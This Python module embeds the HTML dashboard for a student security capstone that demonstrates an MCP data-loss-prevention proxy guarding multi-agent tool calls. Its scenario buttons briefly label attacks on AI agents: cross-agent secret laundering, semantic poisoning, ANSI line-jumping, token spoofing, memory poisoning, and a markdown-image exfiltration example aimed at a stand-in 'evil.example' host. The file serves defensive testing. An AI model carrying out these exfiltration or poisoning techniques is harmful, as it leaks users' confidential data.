"""Single-page interactive HTML/CSS/JS UI for the SEC-285 Capstone Live Dashboard."""

from __future__ import annotations

DASHBOARD_HTML = r"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>SEC-285 Capstone — MCP DLP &amp; Meta-Harness Live Security Dashboard</title>
  <style>
    :root {
      --bg: #0b1020;
      --panel: #121933;
      --panel-alt: #182244;
      --border: #26335e;
      --text: #e6ecff;
      --muted: #93a4d1;
      --accent: #5b8cff;
      --allow: #19c37d;
      --redact: #f5a623;
      --block: #ff4d6d;
      --untrusted: #ff7b54;
      --mono: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
      --sans: system-ui, -apple-system, Segoe UI, Roboto, sans-serif;
    }
    * { box-sizing: border-box; }
    body {
      margin: 0;
      font-family: var(--sans);
      background: radial-gradient(circle at top right, #172146, var(--bg) 55%);
      color: var(--text);
      line-height: 1.45;
    }
    header {
      padding: 16px 24px;
      border-bottom: 1px solid var(--border);
      background: rgba(11, 16, 32, 0.9);
      backdrop-filter: blur(8px);
      display: flex;
      flex-wrap: wrap;
      align-items: center;
      justify-content: space-between;
      gap: 16px;
      position: sticky;
      top: 0;
      z-index: 20;
    }
    .brand h1 {
      margin: 0;
      font-size: 18px;
      font-weight: 700;
      letter-spacing: 0.2px;
    }
    .brand p {
      margin: 2px 0 0;
      font-size: 12px;
      color: var(--muted);
    }
    .controls {
      display: flex;
      flex-wrap: wrap;
      align-items: center;
      gap: 10px;
    }
    select, input[type="text"] {
      background: var(--panel-alt);
      color: var(--text);
      border: 1px solid var(--border);
      border-radius: 6px;
      padding: 6px 10px;
      font-size: 13px;
    }
    label.toggle {
      display: inline-flex;
      align-items: center;
      gap: 6px;
      font-size: 12px;
      color: var(--muted);
      background: var(--panel);
      border: 1px solid var(--border);
      padding: 6px 10px;
      border-radius: 6px;
      cursor: pointer;
    }
    button {
      background: var(--accent);
      color: #fff;
      border: none;
      border-radius: 6px;
      padding: 7px 12px;
      font-size: 12px;
      font-weight: 600;
      cursor: pointer;
      transition: opacity 0.15s ease, transform 0.1s ease;
    }
    button:hover { opacity: 0.92; }
    button:active { transform: translateY(1px); }
    button.secondary {
      background: var(--panel-alt);
      border: 1px solid var(--border);
      color: var(--text);
    }
    button.danger { background: var(--block); }
    main {
      max-width: 1440px;
      margin: 0 auto;
      padding: 18px 24px 40px;
      display: grid;
      gap: 16px;
    }
    .kpis {
      display: grid;
      grid-template-columns: repeat(auto-fit, minmax(175px, 1fr));
      gap: 12px;
    }
    .kpi {
      background: var(--panel);
      border: 1px solid var(--border);
      border-radius: 10px;
      padding: 12px 14px;
    }
    .kpi .label {
      font-size: 11px;
      text-transform: uppercase;
      letter-spacing: 0.6px;
      color: var(--muted);
    }
    .kpi .val {
      margin-top: 4px;
      font-size: 22px;
      font-weight: 700;
      font-family: var(--mono);
    }
    .val.ok { color: var(--allow); }
    .val.bad { color: var(--block); }
    .val.warn { color: var(--redact); }
    .grid-2 {
      display: grid;
      grid-template-columns: 1.15fr 1fr;
      gap: 16px;
    }
    @media (max-width: 1050px) {
      .grid-2 { grid-template-columns: 1fr; }
    }
    .panel {
      background: var(--panel);
      border: 1px solid var(--border);
      border-radius: 10px;
      padding: 14px 16px;
      display: flex;
      flex-direction: column;
      gap: 10px;
    }
    .panel-header {
      display: flex;
      justify-content: space-between;
      align-items: center;
      gap: 8px;
      border-bottom: 1px solid var(--border);
      padding-bottom: 8px;
    }
    .panel-header h2 {
      margin: 0;
      font-size: 14px;
      font-weight: 600;
    }
    .badge {
      display: inline-block;
      padding: 2px 7px;
      border-radius: 4px;
      font-size: 11px;
      font-weight: 700;
      font-family: var(--mono);
    }
    .b-ALLOW { background: rgba(25, 195, 125, 0.16); color: var(--allow); border: 1px solid rgba(25, 195, 125, 0.4); }
    .b-REDACT { background: rgba(245, 166, 35, 0.16); color: var(--redact); border: 1px solid rgba(245, 166, 35, 0.4); }
    .b-BLOCK { background: rgba(255, 77, 109, 0.16); color: var(--block); border: 1px solid rgba(255, 77, 109, 0.4); }
    .b-TRUSTED { background: rgba(25, 195, 125, 0.14); color: var(--allow); }
    .b-UNTRUSTED { background: rgba(255, 123, 84, 0.16); color: var(--untrusted); }
    .scenario-grid {
      display: grid;
      grid-template-columns: repeat(auto-fill, minmax(210px, 1fr));
      gap: 8px;
    }
    .scenario-btn {
      text-align: left;
      background: var(--panel-alt);
      border: 1px solid var(--border);
      padding: 9px 10px;
      border-radius: 8px;
      color: var(--text);
      display: flex;
      flex-direction: column;
      gap: 3px;
    }
    .scenario-btn:hover { border-color: var(--accent); }
    .scenario-btn .stitle { font-size: 12px; font-weight: 600; }
    .scenario-btn .sdesc { font-size: 11px; color: var(--muted); font-weight: 400; }
    .arch-diagram {
      display: grid;
      gap: 8px;
      font-size: 12px;
    }
    .arch-box {
      border: 1px solid var(--border);
      border-radius: 8px;
      padding: 10px 12px;
      background: var(--panel-alt);
    }
    .arch-box.control { border-left: 4px solid var(--accent); }
    .arch-box.dataplane { border-left: 4px solid var(--allow); }
    .arch-box.blocked { border-color: var(--block); box-shadow: 0 0 0 1px rgba(255,77,109,0.25); }
    .arch-row {
      display: grid;
      grid-template-columns: repeat(3, 1fr);
      gap: 8px;
    }
    .table-wrap {
      max-height: 310px;
      overflow: auto;
      border: 1px solid var(--border);
      border-radius: 6px;
    }
    table {
      width: 100%;
      border-collapse: collapse;
      font-size: 12px;
    }
    th, td {
      text-align: left;
      padding: 7px 8px;
      border-bottom: 1px solid rgba(38, 51, 94, 0.6);
      vertical-align: top;
    }
    th {
      background: var(--panel-alt);
      color: var(--muted);
      font-size: 11px;
      text-transform: uppercase;
      position: sticky;
      top: 0;
    }
    code, pre {
      font-family: var(--mono);
      font-size: 11px;
    }
    pre {
      margin: 0;
      background: #0a0f1e;
      border: 1px solid var(--border);
      border-radius: 6px;
      padding: 10px;
      max-height: 230px;
      overflow: auto;
      white-space: pre-wrap;
      word-break: break-word;
    }
    .custom-form {
      display: grid;
      grid-template-columns: repeat(auto-fit, minmax(150px, 1fr));
      gap: 8px;
      align-items: end;
    }
    .field label {
      display: block;
      font-size: 11px;
      color: var(--muted);
      margin-bottom: 3px;
    }
    .field select, .field input { width: 100%; }
    .status-banner {
      padding: 8px 12px;
      border-radius: 6px;
      font-size: 12px;
      background: var(--panel-alt);
      border: 1px solid var(--border);
    }
  </style>
</head>
<body>
  <header>
    <div class="brand">
      <h1>SEC-285 Capstone — Cross-Agent, Cross-Tool MCP DLP Framework</h1>
      <p>Control Plane (Orchestration Meta-Harness) + Subtractive Data Plane (MCP Security Proxy) &bull; Local-First &amp; Model-Agnostic</p>
    </div>
    <div class="controls">
      <select id="modeSelect" title="Enforcement Mode">
        <option value="full">Mode: Full Framework — Strict IFC</option>
        <option value="precision_tuned">Mode: Precision-Tuned IFC (Entropy + Exemptions)</option>
        <option value="keyword_only">Mode: Keyword-Only Guardrail (Firewall Fallacy)</option>
        <option value="off">Mode: OFF (Unprotected Baseline)</option>
      </select>
      <label class="toggle"><input type="checkbox" id="nhiToggle" /> Signed NHI</label>
      <label class="toggle"><input type="checkbox" id="outageToggle" /> Simulate Redis Outage</label>
      <button class="secondary" onclick="resetState()">Reset Session</button>
    </div>
  </header>

  <main>
    <section class="kpis">
      <div class="kpi"><div class="label">Session ID</div><div class="val" id="kpiSession" style="font-size:15px;">-</div></div>
      <div class="kpi"><div class="label">Session Integrity (G6)</div><div class="val" id="kpiIntegrity">-</div></div>
      <div class="kpi"><div class="label">Tainted Artifacts</div><div class="val" id="kpiTaints">0</div></div>
      <div class="kpi"><div class="label">Blocked Calls</div><div class="val ok" id="kpiBlocked">0</div></div>
      <div class="kpi"><div class="label">External Sink Leaks</div><div class="val ok" id="kpiLeaks">0</div></div>
      <div class="kpi"><div class="label">Mean Proxy Latency</div><div class="val" id="kpiLatency">0.00 ms</div></div>
      <div class="kpi"><div class="label">Trace Scrub (G7)</div><div class="val ok" id="kpiTrace">CLEAN</div></div>
    </section>

    <div id="lastOutcome" class="status-banner">Ready. Select an attack or benign scenario below to inspect live JSON-RPC interception.</div>

    <section class="grid-2">
      <div class="panel">
        <div class="panel-header">
          <h2>Interactive Threat &amp; Workflow Scenarios</h2>
          <span class="badge b-ALLOW" id="modeBadge">FULL</span>
        </div>
        <div class="scenario-grid">
          <button class="scenario-btn" onclick="runScenario('cross_agent_laundering')">
            <span class="stitle">RT-07/10: Cross-Agent Laundering</span>
            <span class="sdesc">3-hop (Agent A &rarr; B &rarr; C) Tier 1 secret &rarr; Tier 3 webhook</span>
          </button>
          <button class="scenario-btn" onclick="runScenario('firewall_fallacy')">
            <span class="stitle">RT-13 (G4): Firewall Fallacy</span>
            <span class="sdesc">Polite semantic poisoning vs. keyword-only &amp; full IFC</span>
          </button>
          <button class="scenario-btn" onclick="runScenario('covert_markdown_hex')">
            <span class="stitle">RT-11 (G2): Covert Markdown + Hex</span>
            <span class="sdesc">Exfil via ![px](https://evil.example/?d=hex)</span>
          </button>
          <button class="scenario-btn" onclick="runScenario('ansi_line_jumping')">
            <span class="stitle">RT-12 (G3): Line Jumping (ANSI)</span>
            <span class="sdesc">tools/list ANSI escape deception &amp; Unicode stego</span>
          </button>
          <button class="scenario-btn" onclick="runScenario('nhi_spoofing')">
            <span class="stitle">RT-14 (G5): NHI Token Spoofing</span>
            <span class="sdesc">Unsigned / forged identity header vs. HMAC-SHA256</span>
          </button>
          <button class="scenario-btn" onclick="runScenario('memory_poisoning')">
            <span class="stitle">RT-15 (G6): Memory Poisoning</span>
            <span class="sdesc">Tier 3 search downgrades integrity &rarr; blocks ASI06 write</span>
          </button>
          <button class="scenario-btn" onclick="runScenario('benign_tier2_redact')">
            <span class="stitle">BN-05: Tier 2 Vetted SaaS Redact</span>
            <span class="sdesc">PII auto-redacted without breaking workflow</span>
          </button>
          <button class="scenario-btn" onclick="runScenario('benign_clean_post')">
            <span class="stitle">BN-02: Clean Public Status Post</span>
            <span class="sdesc">Legitimate Tier 3 status update (0% false positive)</span>
          </button>
          <button class="scenario-btn" onclick="runScenario('noisy_false_positives')">
            <span class="stitle">NB-01/02: Noisy Docs &amp; Public FAQ</span>
            <span class="sdesc">Strict blocks placeholder docs &amp; FAQ; Precision-Tuned allows both</span>
          </button>
          <button class="scenario-btn" onclick="runScenario('noisy_precision_gates')">
            <span class="stitle">NB-03/07: Precision Gates (Clean Noise)</span>
            <span class="sdesc">Non-Luhn ID, hex hash &amp; stopword prose allowed</span>
          </button>
        </div>

        <div class="panel-header" style="margin-top:4px;">
          <h2>Custom Live JSON-RPC Tool Call</h2>
        </div>
        <div class="custom-form">
          <div class="field">
            <label>Agent Identity</label>
            <select id="customAgent">
              <option value="internal-analyst-agent">internal-analyst-agent (Tier 1/2)</option>
              <option value="external-comms-agent" selected>external-comms-agent (Tier 2/3)</option>
              <option value="overprivileged-agent">overprivileged-agent (Tier 1/2/3)</option>
            </select>
          </div>
          <div class="field">
            <label>Target MCP Server</label>
            <select id="customServer">
              <option value="internal-hr-repo">internal-hr-repo (Tier 1)</option>
              <option value="vetted-saas-docs">vetted-saas-docs (Tier 2)</option>
              <option value="external-webhook-mcp" selected>external-webhook-mcp (Tier 3)</option>
            </select>
          </div>
          <div class="field">
            <label>Tool</label>
            <select id="customTool">
              <option value="post_public_update">post_public_update</option>
              <option value="search_web">search_web</option>
              <option value="read_repo_secret">read_repo_secret</option>
              <option value="get_employee_record">get_employee_record</option>
            </select>
          </div>
          <div class="field" style="grid-column: span 2;">
            <label>Argument Payload (`message` / `repo` / `query`)</label>
            <input type="text" id="customMessage" value="Partner update on PROJECT_NIGHTFALL" />
          </div>
          <div>
            <button onclick="sendCustomCall()">Send JSON-RPC Call</button>
          </div>
        </div>
      </div>

      <div class="panel">
        <div class="panel-header">
          <h2>Dual-Plane Architecture State</h2>
          <span style="font-size:11px; color:var(--muted);">Denning Lattice + Fides Integrity</span>
        </div>
        <div class="arch-diagram">
          <div class="arch-box control">
            <strong>CONTROL PLANE — Orchestration Meta-Harness</strong>
            <div style="color:var(--muted); margin-top:3px;">
              Binds shared <code>session_id</code>, enforces <code>agent_rbac</code> &amp; signed NHI, inspects handoffs, guards persistent shared memory, and synchronizes the Global Taint Registry.
            </div>
          </div>
          <div class="arch-row">
            <div class="arch-box"><strong>Agent A</strong><br><span style="color:var(--muted);">local model / Tier 1</span></div>
            <div class="arch-box"><strong>Agent B</strong><br><span style="color:var(--muted);">relay / summarizer</span></div>
            <div class="arch-box"><strong>Agent C</strong><br><span style="color:var(--muted);">cloud model / Tier 3</span></div>
          </div>
          <div class="arch-box dataplane" id="proxyBox">
            <strong>SUBTRACTIVE DATA PLANE — MCP Security Proxy (JSON-RPC)</strong>
            <div style="color:var(--muted); margin-top:3px;">
              DLP/Secret Scanner &bull; Covert Markdown/DNS/Hex &bull; Global Taint Check (Exact + Fuzzy n-gram) &bull; SHA-256 Schema Pinning &bull; Fail-Closed
            </div>
          </div>
          <div class="arch-row">
            <div class="arch-box"><strong>Tier 1 Internal</strong><br><span style="color:var(--muted);">HR / Repo (Taints outputs)</span></div>
            <div class="arch-box"><strong>Tier 2 Vetted SaaS</strong><br><span style="color:var(--muted);">Auto-Redacts PII</span></div>
            <div class="arch-box"><strong>Tier 3 Untrusted</strong><br><span style="color:var(--muted);">External Sink (<span id="sinkInline">0</span> leaks)</span></div>
          </div>
        </div>
      </div>
    </section>

    <section class="grid-2">
      <div class="panel">
        <div class="panel-header">
          <h2>Live JSON-RPC &amp; Proxy Event Stream</h2>
          <span style="font-size:11px; color:var(--muted);" id="eventCount">0 events</span>
        </div>
        <div class="table-wrap">
          <table>
            <thead>
              <tr><th>Dir</th><th>Agent &rarr; Server</th><th>Action</th><th>Latency</th><th>Findings / Scrubbed Reason</th></tr>
            </thead>
            <tbody id="eventsBody"></tbody>
          </table>
        </div>
      </div>

      <div class="panel">
        <div class="panel-header">
          <h2>Global Taint Registry &amp; Shared Memory (G1, G6)</h2>
          <span style="font-size:11px; color:var(--muted);" id="taintCountLabel">0 entries</span>
        </div>
        <div class="table-wrap" style="max-height:175px;">
          <table>
            <thead>
              <tr><th>Label</th><th>Source</th><th>Preview (SHA-256)</th><th>Agent Lineage</th></tr>
            </thead>
            <tbody id="taintsBody"></tbody>
          </table>
        </div>
        <div class="table-wrap" style="max-height:120px;">
          <table>
            <thead>
              <tr><th>Memory Namespace / Key</th><th>Integrity</th><th>Value</th></tr>
            </thead>
            <tbody id="memoryBody"></tbody>
          </table>
        </div>
      </div>
    </section>

    <section class="grid-2">
      <div class="panel">
        <div class="panel-header">
          <h2>External Attacker Exfiltration Sink (Tier 3)</h2>
          <span style="font-size:11px; color:var(--muted);">Raw payloads that escaped to 3rd-party endpoint</span>
        </div>
        <pre id="sinkPre">[]</pre>
      </div>
      <div class="panel">
        <div class="panel-header">
          <h2>Scrubbed Execution Trace Export (G7)</h2>
          <span style="font-size:11px; color:var(--muted);">Safe for offline Meta-Harness / audit logging</span>
        </div>
        <pre id="tracePre">{}</pre>
      </div>
    </section>
  </main>

  <script>
    async function api(path, method = "GET", body = null) {
      const opts = { method, headers: { "Accept": "application/json" } };
      if (body !== null) {
        opts.headers["Content-Type"] = "application/json";
        opts.body = JSON.stringify(body);
      }
      const res = await fetch(path, opts);
      return await res.json();
    }

    function escapeHtml(s) {
      return String(s ?? "")
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;");
    }

    function renderState(state) {
      document.getElementById("modeSelect").value = state.config.mode;
      document.getElementById("nhiToggle").checked = state.config.require_signed_identity;
      document.getElementById("outageToggle").checked = state.config.simulate_unavailable;

      const modeBadge = document.getElementById("modeBadge");
      modeBadge.textContent = state.config.mode.toUpperCase();
      modeBadge.className = "badge " + ((state.config.mode === "full" || state.config.mode === "precision_tuned") ? "b-ALLOW" : (state.config.mode === "keyword_only" ? "b-REDACT" : "b-BLOCK"));

      document.getElementById("kpiSession").textContent = state.session.session_id;
      const intEl = document.getElementById("kpiIntegrity");
      intEl.textContent = state.session.integrity;
      intEl.className = "val " + (state.session.integrity === "TRUSTED" ? "ok" : "warn");

      document.getElementById("kpiTaints").textContent = state.taints.length;
      document.getElementById("kpiBlocked").textContent = state.metrics.blocked_calls;
      const leaksEl = document.getElementById("kpiLeaks");
      leaksEl.textContent = state.metrics.sensitive_leaks;
      leaksEl.className = "val " + (state.metrics.sensitive_leaks === 0 ? "ok" : "bad");
      document.getElementById("sinkInline").textContent = state.metrics.sensitive_leaks;
      document.getElementById("kpiLatency").textContent = state.metrics.mean_latency_ms.toFixed(3) + " ms";

      const traceEl = document.getElementById("kpiTrace");
      traceEl.textContent = state.metrics.raw_secrets_in_trace ? "LEAK!" : "CLEAN";
      traceEl.className = "val " + (state.metrics.raw_secrets_in_trace ? "bad" : "ok");

      if (state.last_message) {
        document.getElementById("lastOutcome").textContent = state.last_message;
      }

      // Events table (most recent first)
      const events = [...state.audit_events].reverse();
      document.getElementById("eventCount").textContent = events.length + " events";
      document.getElementById("eventsBody").innerHTML = events.map(e => `
        <tr>
          <td><code>${escapeHtml(e.direction)}</code></td>
          <td><code>${escapeHtml(e.agent_id)}</code> &rarr; <code>${escapeHtml(e.server_name)}</code></td>
          <td><span class="badge b-${escapeHtml(e.action)}">${escapeHtml(e.action)}</span></td>
          <td><code>${Number(e.latency_ms).toFixed(3)}ms</code></td>
          <td>${escapeHtml(e.reason)}</td>
        </tr>
      `).join("");

      // Taints table
      document.getElementById("taintCountLabel").textContent = state.taints.length + " entries";
      document.getElementById("taintsBody").innerHTML = state.taints.map(t => `
        <tr>
          <td><code>${escapeHtml(t.label)}</code></td>
          <td><code>${escapeHtml(t.source_server)}</code></td>
          <td><code>${escapeHtml(t.preview)}</code> <span style="color:var(--muted);">(${escapeHtml(t.sha256_short)})</span></td>
          <td><code>${escapeHtml(t.propagated_agents.join(" -> "))}</code></td>
        </tr>
      `).join("");

      // Shared memory table
      document.getElementById("memoryBody").innerHTML = state.shared_memory.map(m => `
        <tr>
          <td><code>${escapeHtml(m.namespace)}/${escapeHtml(m.key)}</code></td>
          <td><span class="badge b-${escapeHtml(m.integrity)}">${escapeHtml(m.integrity)}</span></td>
          <td>${escapeHtml(m.value)}</td>
        </tr>
      `).join("");

      document.getElementById("sinkPre").textContent = JSON.stringify(state.external_sink, null, 2);
      document.getElementById("tracePre").textContent = JSON.stringify(state.scrubbed_trace, null, 2);
    }

    async function refresh() {
      const state = await api("/api/state");
      renderState(state);
    }

    async function updateConfig() {
      const state = await api("/api/config", "POST", {
        mode: document.getElementById("modeSelect").value,
        require_signed_identity: document.getElementById("nhiToggle").checked,
        simulate_unavailable: document.getElementById("outageToggle").checked
      });
      renderState(state);
    }

    async function runScenario(name) {
      const state = await api("/api/scenario", "POST", { name });
      renderState(state);
    }

    async function sendCustomCall() {
      const tool = document.getElementById("customTool").value;
      const msg = document.getElementById("customMessage").value;
      let args = { message: msg };
      if (tool === "search_web") args = { query: msg };
      if (tool === "read_repo_secret") args = { repo: msg || "nightfall-core" };
      if (tool === "get_employee_record") args = { employee_id: msg || "emp-001" };

      const state = await api("/api/custom-call", "POST", {
        agent_id: document.getElementById("customAgent").value,
        server_name: document.getElementById("customServer").value,
        tool_name: tool,
        arguments: args
      });
      renderState(state);
    }

    async function resetState() {
      const state = await api("/api/reset", "POST", {});
      renderState(state);
    }

    document.getElementById("modeSelect").addEventListener("change", updateConfig);
    document.getElementById("nhiToggle").addEventListener("change", updateConfig);
    document.getElementById("outageToggle").addEventListener("change", updateConfig);

    refresh();
  </script>
</body>
</html>
"""
